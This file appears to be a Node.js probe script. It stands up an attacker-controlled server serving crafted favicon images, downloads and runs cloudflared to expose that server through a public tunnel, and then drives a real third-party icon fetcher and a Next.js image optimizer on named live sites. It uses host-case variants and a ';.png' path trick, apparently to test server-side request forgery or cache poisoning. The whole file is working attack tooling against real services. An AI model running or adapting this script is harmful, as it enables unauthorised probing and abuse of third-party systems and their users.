const http=require('http'),fs=require('fs'),cp=require('child_process'),crypto=require('crypto');
const PNG=Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==','base64');
const GIF=Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7','base64');
const JPEG=Buffer.from('/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/2wBDAQkJCQwLDBgNDRgyIRwhMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjL/wAARCAABAAEDASIAAhEBAxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcICQoL/8QAtRAAAgEDAwIEAwUFBAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS0fAkM2JyggkKFhcYGRolJicoKSo0NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi4+Tl5ufo6erx8vP09fb3+Pn6/8QAHwEAAwEBAQEBAQEBAQAAAAAAAAECAwQFBgcICQoL/8QAtREAAgECBAQDBAcFBAQAAQJ3AAECAxEEBSExBhJBUQdhcRMiMoEIFEKRobHBCSMzUvAVYnLRChYkNOEl8RcYGRomJygpKjU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6goOEhYaHiImKkpOUlZaXmJmaoqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4uPk5ebn6Onq8vP09fb3+Pn6/9oADAMBAAIRAxEAPwD3+iiigD//2Q==','base64');
const WEBP=Buffer.from('UklGRhoAAABXRUJQVlA4TA0AAAAvAAAAEAcQERGIiP4HAA==','base64');
const entries=[[256,3,1,1],[257,3,1,1],[258,3,1,8],[259,3,1,1],[262,3,1,1],[273,4,1,0],[277,3,1,1],[278,4,1,1],[279,4,1,1]];
let out=Buffer.alloc(8); out.write('II*\x00',0,'binary'); out.writeUInt32LE(8,4);
const ifd=Buffer.alloc(2+12*entries.length+4); ifd.writeUInt16LE(entries.length,0);
const pixOff=8+2+12*entries.length+4;
entries.forEach((e,i)=>{const o=2+12*i; ifd.writeUInt16LE(e[0],o); ifd.writeUInt16LE(e[1],o+2); ifd.writeUInt32LE(e[2],o+4); ifd.writeUInt32LE(e[0]===273?pixOff:e[3],o+8);});
const TIFF=Buffer.concat([out,ifd,Buffer.from([0])]);
const FMTS=[['png','image/png',PNG],['gif','image/gif',GIF],['jpeg','image/jpeg',JPEG],['webp','image/webp',WEBP],['tiff','image/tiff',TIFF]];
let counter=0; const log=[];
const srv=http.createServer((req,res)=>{
  const host=req.headers.host||'x';
  if(req.url.startsWith('/favicon.ico')){
    const f=FMTS[counter%FMTS.length]; counter++; log.push('FAV '+host+' -> '+f[0]);
    const body='<html><head><link rel="icon" href="https://'+host+'/img?f='+f[0]+'"></head><body>ok</body></html>';
    res.writeHead(200,{'Content-Type':'text/html','Content-Length':Buffer.byteLength(body)}); res.end(body); return;
  }
  if(req.url.startsWith('/img')){
    const n=(new URL(req.url,'http://x').searchParams.get('f')||'png');
    const f=FMTS.find(x=>x[0]===n)||FMTS[0]; log.push('IMG '+n);
    res.writeHead(200,{'Content-Type':f[1],'Content-Length':f[2].length}); res.end(f[2]); return;
  }
  res.writeHead(404); res.end();
});
const sha=b=>crypto.createHash('sha256').update(b).digest('hex').slice(0,16);
async function get(u,ms=25000){const r=await fetch(u,{redirect:'follow',signal:AbortSignal.timeout(ms)});const b=Buffer.from(await r.arrayBuffer());return {st:r.status,ct:r.headers.get('content-type')||'',len:b.length,sha:sha(b),b};}
(async()=>{
 srv.listen(18099);
 try{cp.execSync('curl -sL https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64 -o /tmp/cfd && chmod +x /tmp/cfd',{timeout:120000});}catch(e){console.log('CFD_DL_ERR',String(e).slice(0,200));}
 const cf=cp.spawn('/tmp/cfd',['tunnel','--url','http://127.0.0.1:18099','--no-autoupdate'],{stdio:['ignore','pipe','pipe']});
 let cfout=''; cf.stdout.on('data',d=>cfout+=d); cf.stderr.on('data',d=>cfout+=d);
 let url=null; for(let i=0;i<60;i++){const m=cfout.match(/https:\/\/[a-z0-9-]+\.trycloudflare\.com/); if(m){url=m[0];break;} await new Promise(r=>setTimeout(r,2000));}
 console.log('TUNNEL',url||'NONE', cfout.includes('429')?'(429)':'');
 if(!url){console.log('CF_TAIL',cfout.replace(/\x1b\[[0-9;]*m/g,'').slice(-400)); srv.close(); cf.kill(); process.exit(0);}
 let selfok=false;
 for(let i=0;i<30;i++){try{const sr=await get(url+'/favicon.ico',8000); if(sr.st===200){selfok=true; console.log('SELF_OK',i); break;}}catch(e){} await new Promise(r=>setTimeout(r,2000));}
 console.log('SELF_READY',selfok);
 const HOST=new URL(url).host; const variants=[HOST]; {
  for(let k=1;k<=4;k++){let v='';let seen=0;for(const c of HOST){if(/[a-z]/.test(c)&&seen<k){v+=c.toUpperCase();seen++;}else v+=c;} variants.push(v);}
 }
 for(const v of variants){
  let vr; try{vr=await get('https://vault.stormtrade.dev/icons/'+v+'/icon.png');}catch(e){console.log('VAULT_ERR',v,String(e).slice(0,120));continue;}
  console.log('VAULT',v,'ST',vr.st,'CT',vr.ct,'LEN',vr.len,'SHA',vr.sha);
  try{
   const opt='https://upscale.trade/_next/image;.png?url='+encodeURIComponent('https://vault.stormtrade.dev/icons/'+v+'/icon.png')+'&w=32&q=75';
   const or=await get(opt);
   console.log('OPT',v,'ST',or.st,'CT',or.ct,'LEN',or.len,'SHA',or.sha,'BODY',or.b.toString('utf8').slice(0,120).replace(/\n/g,' '));
  }catch(e){console.log('OPT_ERR',v,String(e).slice(0,120));}
  await new Promise(r=>setTimeout(r,2500));
 }
 console.log('SRVLOG',log.join(' | '));
 srv.close(); cf.kill(); process.exit(0);
})().catch(e=>{console.log('FATAL',String(e).slice(0,200));process.exit(1);});
